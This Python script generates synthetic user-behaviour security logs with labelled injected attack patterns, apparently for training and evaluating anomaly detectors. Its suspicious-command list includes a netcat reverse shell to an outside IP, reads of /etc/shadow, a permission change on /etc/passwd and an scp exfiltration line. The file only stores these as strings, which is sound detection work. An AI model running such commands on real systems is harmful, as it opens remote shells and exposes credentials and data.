import random
import uuid
import json
from datetime import datetime, timedelta
import pandas as pd
import numpy as np
from faker import Faker

fake = Faker()

# Seed setup for reproducibility
random.seed(42)
np.random.seed(42)
Faker.seed(42)

GEO_LOCATIONS = [
    {"name": "San Francisco, CA, USA", "lat": 37.7749, "lon": -122.4194},
    {"name": "New York, NY, USA", "lat": 40.7128, "lon": -74.0060},
    {"name": "London, UK", "lat": 51.5074, "lon": -0.1278},
    {"name": "Frankfurt, Germany", "lat": 50.1109, "lon": 8.6821},
    {"name": "Tokyo, Japan", "lat": 35.6762, "lon": 139.6503},
    {"name": "Sydney, Australia", "lat": -33.8688, "lon": 151.2093},
    {"name": "Sao Paulo, Brazil", "lat": -23.5505, "lon": -46.6333},
    {"name": "Singapore", "lat": 1.3521, "lon": 103.8198}
]

STANDARD_RESOURCES = [
    "/api/v1/auth/login",
    "/api/v1/user/profile",
    "/dashboard",
    "/reports/monthly",
    "/documents/shared",
    "/api/v1/notifications"
]

SENSITIVE_RESOURCES = [
    "/admin/config",
    "/db/backup/export",
    "/api/v1/payroll/all",
    "/security/audit_logs",
    "/keys/master_vault",
    "/sys/kernel/debug"
]

BENIGN_COMMANDS = [
    "ls -la",
    "cat /var/log/app.log",
    "git status",
    "npm run build",
    "docker ps",
    "curl http://localhost:8000/health"
]

SUSPICIOUS_COMMANDS = [
    "sudo su",
    "cat /etc/shadow",
    "chmod 777 /etc/passwd",
    "nc -e /bin/sh 185.220.101.5 4444",
    "dump_credentials --all",
    "scp -r /db/exports/ user@remote:"
]

class SyntheticSecurityDataGenerator:
    """
    Generates synthetic UEBA access logs matching realistic cybersecurity behavioral specifications.
    Simulates habitual baselines and 7 distinct attack patterns + 1 edge case (insider drift).
    Ground truth labels are attached during synthesis and stored separately for model evaluation.
    """

    def __init__(self, num_entities: int = 100):
        self.num_entities = num_entities
        self.entities = self._generate_entities()

    def _generate_entities(self):
        entities = []
        for i in range(self.num_entities):
            if i < int(self.num_entities * 0.7):
                entity_type = "user"
                entity_id = f"usr_{fake.unique.first_name().lower()}_{i:03d}"
            elif i < int(self.num_entities * 0.85):
                entity_type = "service_account"
                entity_id = f"svc_{fake.word().lower()}_{i:03d}"
            else:
                entity_type = "edge_device"
                entity_id = f"dev_{fake.word().lower()}_{i:03d}"

            primary_geo = random.choice(GEO_LOCATIONS)
            mac_addr = fake.mac_address()
            os_name = random.choice(["Windows 11", "macOS Sonoma", "Ubuntu 22.04 LTS", "Android 14"])
            
            entities.append({
                "entity_id": entity_id,
                "entity_type": entity_type,
                "department": random.choice(["Engineering", "Finance", "HR", "DevOps", "Executive"]),
                "primary_geo": primary_geo,
                "home_ip": fake.ipv4_public(),
                "device_fingerprint": {
                    "os": os_name,
                    "mac": mac_addr,
                    "browser": random.choice(["Chrome 122", "Firefox 123", "Safari 17"])
                },
                "usual_auth": "biometric" if entity_type == "user" else ("token" if entity_type == "service_account" else "certificate")
            })
        return entities

    def generate_dataset(self, num_events: int = 10000, attack_rate: float = 0.02, start_time: datetime = None):
        if not start_time:
            start_time = datetime.now() - timedelta(days=7)

        events = []
        labels = []
        
        # Calculate normal vs attack target counts
        num_attacks = int(num_events * attack_rate)
        num_normal = num_events - num_attacks

        current_time = start_time
        time_step = timedelta(seconds=int((7 * 24 * 3600) / num_events))

        # 1. Generate Normal Baseline Events
        for _ in range(num_normal):
            entity = random.choice(self.entities)
            current_time += time_step * random.uniform(0.5, 1.5)
            
            # Normal user behavior (business hours bias for human users)
            is_off_hours = False
            if entity["entity_type"] == "user":
                # 85% events during 08:00 - 18:00
                if random.random() < 0.85:
                    hour = random.randint(8, 17)
                    current_time = current_time.replace(hour=hour, minute=random.randint(0, 59))
                else:
                    is_off_hours = True

            cmd_seq = []
            if entity["entity_type"] != "edge_device" and random.random() < 0.3:
                cmd_seq = random.sample(BENIGN_COMMANDS, k=random.randint(1, 3))

            event = {
                "log_id": str(uuid.uuid4()),
                "entity_id": entity["entity_id"],
                "entity_type": entity["entity_type"],
                "timestamp": current_time.isoformat(),
                "source_ip": entity["home_ip"],
                "geo_location": entity["primary_geo"]["name"],
                "geo_lat": entity["primary_geo"]["lat"],
                "geo_lon": entity["primary_geo"]["lon"],
                "resource_accessed": random.choice(STANDARD_RESOURCES),
                "auth_method": entity["usual_auth"],
                "session_duration": random.randint(120, 3600),
                "command_sequence": cmd_seq,
                "device_fingerprint": entity["device_fingerprint"],
                "status": "SUCCESS"
            }
            events.append(event)
            labels.append({"log_id": event["log_id"], "ground_truth_label": "normal", "anomaly_category": "benign"})

        # 2. Inject Attack Patterns (0.5% - 3.0% per attack type)
        attack_types = [
            "brute_force",
            "impossible_travel",
            "credential_stuffing",
            "lateral_movement",
            "device_spoofing",
            "low_slow_exfil",
            "insider_drift"
        ]

        attacks_per_type = max(1, num_attacks // len(attack_types))

        for attack_type in attack_types:
            for _ in range(attacks_per_type):
                entity = random.choice(self.entities)
                attack_time = start_time + timedelta(seconds=random.randint(0, 7 * 24 * 3600))
                
                injected_events, injected_labels = self._simulate_attack_pattern(entity, attack_type, attack_time)
                events.extend(injected_events)
                labels.extend(injected_labels)

        # Convert to DataFrames and sort chronologically
        events_df = pd.DataFrame(events)
        labels_df = pd.DataFrame(labels)

        events_df["timestamp_dt"] = pd.to_datetime(events_df["timestamp"])
        events_df = events_df.sort_values("timestamp_dt").drop(columns=["timestamp_dt"]).reset_index(drop=True)
        
        # Sync labels dataframe order
        labels_df = labels_df.set_index("log_id").reindex(events_df["log_id"]).reset_index()

        return events_df, labels_df

    def _simulate_attack_pattern(self, entity, attack_type, base_time):
        events = []
        labels = []

        if attack_type == "brute_force":
            # 10 to 30 rapid failed login attempts from a single source IP in < 2 minutes
            attacker_ip = fake.ipv4_public()
            for i in range(random.randint(10, 25)):
                ts = base_time + timedelta(seconds=i * 4)
                event = {
                    "log_id": str(uuid.uuid4()),
                    "entity_id": entity["entity_id"],
                    "entity_type": entity["entity_type"],
                    "timestamp": ts.isoformat(),
                    "source_ip": attacker_ip,
                    "geo_location": entity["primary_geo"]["name"],
                    "geo_lat": entity["primary_geo"]["lat"],
                    "geo_lon": entity["primary_geo"]["lon"],
                    "resource_accessed": "/api/v1/auth/login",
                    "auth_method": "password",
                    "session_duration": random.randint(1, 5),
                    "command_sequence": [],
                    "device_fingerprint": entity["device_fingerprint"],
                    "status": "FAILURE"
                }
                events.append(event)
                labels.append({"log_id": event["log_id"], "ground_truth_label": "anomaly", "anomaly_category": "brute_force"})

        elif attack_type == "impossible_travel":
            # Legitimate login in primary geo, followed 15 minutes later by distant geo
            distant_geo = random.choice([g for g in GEO_LOCATIONS if g["name"] != entity["primary_geo"]["name"]])
            
            # Legitimate event
            event1 = {
                "log_id": str(uuid.uuid4()),
                "entity_id": entity["entity_id"],
                "entity_type": entity["entity_type"],
                "timestamp": base_time.isoformat(),
                "source_ip": entity["home_ip"],
                "geo_location": entity["primary_geo"]["name"],
                "geo_lat": entity["primary_geo"]["lat"],
                "geo_lon": entity["primary_geo"]["lon"],
                "resource_accessed": "/dashboard",
                "auth_method": entity["usual_auth"],
                "session_duration": 1800,
                "command_sequence": ["ls -la"],
                "device_fingerprint": entity["device_fingerprint"],
                "status": "SUCCESS"
            }
            events.append(event1)
            labels.append({"log_id": event1["log_id"], "ground_truth_label": "normal", "anomaly_category": "benign"})

            # Impossible travel event (15 mins later from foreign IP)
            event2 = {
                "log_id": str(uuid.uuid4()),
                "entity_id": entity["entity_id"],
                "entity_type": entity["entity_type"],
                "timestamp": (base_time + timedelta(minutes=15)).isoformat(),
                "source_ip": fake.ipv4_public(),
                "geo_location": distant_geo["name"],
                "geo_lat": distant_geo["lat"],
                "geo_lon": distant_geo["lon"],
                "resource_accessed": "/api/v1/user/profile",
                "auth_method": "password",
                "session_duration": 600,
                "command_sequence": [],
                "device_fingerprint": entity["device_fingerprint"],
                "status": "SUCCESS"
            }
            events.append(event2)
            labels.append({"log_id": event2["log_id"], "ground_truth_label": "anomaly", "anomaly_category": "impossible_travel"})

        elif attack_type == "credential_stuffing":
            # Attacker IP trying multiple entity IDs with high failure rate
            attacker_ip = fake.ipv4_public()
            for i in range(15):
                target_entity = random.choice(self.entities)
                ts = base_time + timedelta(seconds=i * 10)
                event = {
                    "log_id": str(uuid.uuid4()),
                    "entity_id": target_entity["entity_id"],
                    "entity_type": target_entity["entity_type"],
                    "timestamp": ts.isoformat(),
                    "source_ip": attacker_ip,
                    "geo_location": "Frankfurt, Germany",
                    "geo_lat": 50.1109,
                    "geo_lon": 8.6821,
                    "resource_accessed": "/api/v1/auth/login",
                    "auth_method": "password",
                    "session_duration": random.randint(2, 8),
                    "command_sequence": [],
                    "device_fingerprint": {"os": "Linux x86_64", "mac": "00:11:22:33:44:55", "browser": "Python-requests"},
                    "status": "FAILURE" if random.random() < 0.9 else "SUCCESS"
                }
                events.append(event)
                labels.append({"log_id": event["log_id"], "ground_truth_label": "anomaly", "anomaly_category": "credential_stuffing"})

        elif attack_type == "lateral_movement":
            # Accessing sensitive endpoints and running suspicious commands
            event = {
                "log_id": str(uuid.uuid4()),
                "entity_id": entity["entity_id"],
                "entity_type": entity["entity_type"],
                "timestamp": base_time.isoformat(),
                "source_ip": entity["home_ip"],
                "geo_location": entity["primary_geo"]["name"],
                "geo_lat": entity["primary_geo"]["lat"],
                "geo_lon": entity["primary_geo"]["lon"],
                "resource_accessed": random.choice(SENSITIVE_RESOURCES),
                "auth_method": "token",
                "session_duration": 4200,
                "command_sequence": random.sample(SUSPICIOUS_COMMANDS, k=2),
                "device_fingerprint": entity["device_fingerprint"],
                "status": "SUCCESS"
            }
            events.append(event)
            labels.append({"log_id": event["log_id"], "ground_truth_label": "anomaly", "anomaly_category": "lateral_movement"})

        elif attack_type == "device_spoofing":
            # Same entity_id logging in with completely different OS/MAC address
            spoofed_fingerprint = {
                "os": "Kali Linux 2024.1",
                "mac": fake.mac_address(),
                "browser": "HeadlessChrome"
            }
            event = {
                "log_id": str(uuid.uuid4()),
                "entity_id": entity["entity_id"],
                "entity_type": entity["entity_type"],
                "timestamp": base_time.isoformat(),
                "source_ip": entity["home_ip"],
                "geo_location": entity["primary_geo"]["name"],
                "geo_lat": entity["primary_geo"]["lat"],
                "geo_lon": entity["primary_geo"]["lon"],
                "resource_accessed": "/dashboard",
                "auth_method": "password",
                "session_duration": 1200,
                "command_sequence": ["whoami", "id"],
                "device_fingerprint": spoofed_fingerprint,
                "status": "SUCCESS"
            }
            events.append(event)
            labels.append({"log_id": event["log_id"], "ground_truth_label": "anomaly", "anomaly_category": "device_spoofing"})

        elif attack_type == "low_slow_exfil":
            # Off-hours small volume access over 5 consecutive days
            for day in range(5):
                ts = (base_time + timedelta(days=day)).replace(hour=3, minute=15)
                event = {
                    "log_id": str(uuid.uuid4()),
                    "entity_id": entity["entity_id"],
                    "entity_type": entity["entity_type"],
                    "timestamp": ts.isoformat(),
                    "source_ip": entity["home_ip"],
                    "geo_location": entity["primary_geo"]["name"],
                    "geo_lat": entity["primary_geo"]["lat"],
                    "geo_lon": entity["primary_geo"]["lon"],
                    "resource_accessed": "/db/backup/export",
                    "auth_method": entity["usual_auth"],
                    "session_duration": 300,
                    "command_sequence": ["scp -r /db/exports/ user@remote:"],
                    "device_fingerprint": entity["device_fingerprint"],
                    "status": "SUCCESS"
                }
                events.append(event)
                labels.append({"log_id": event["log_id"], "ground_truth_label": "anomaly", "anomaly_category": "low_slow_exfil"})

        elif attack_type == "insider_drift":
            # Legitimate entity slowly accessing new resources — edge case for FP tuning
            event = {
                "log_id": str(uuid.uuid4()),
                "entity_id": entity["entity_id"],
                "entity_type": entity["entity_type"],
                "timestamp": base_time.isoformat(),
                "source_ip": entity["home_ip"],
                "geo_location": entity["primary_geo"]["name"],
                "geo_lat": entity["primary_geo"]["lat"],
                "geo_lon": entity["primary_geo"]["lon"],
                "resource_accessed": random.choice(SENSITIVE_RESOURCES),
                "auth_method": entity["usual_auth"],
                "session_duration": 2400,
                "command_sequence": ["git status"],
                "device_fingerprint": entity["device_fingerprint"],
                "status": "SUCCESS"
            }
            events.append(event)
            labels.append({"log_id": event["log_id"], "ground_truth_label": "normal", "anomaly_category": "insider_drift"})

        return events, labels


if __name__ == "__main__":
    print("[+] Generating synthetic security access log dataset...")
    gen = SyntheticSecurityDataGenerator(num_entities=50)
    events_df, labels_df = gen.generate_dataset(num_events=1000, attack_rate=0.03)

    print(f"[+] Total Access Log Events: {len(events_df)}")
    print(f"[+] Ground Truth Labels breakdown:")
    print(labels_df["anomaly_category"].value_counts())
    
    print("\n[+] Sample Event Row:")
    print(json.dumps(events_df.iloc[0].to_dict(), indent=2, default=str))
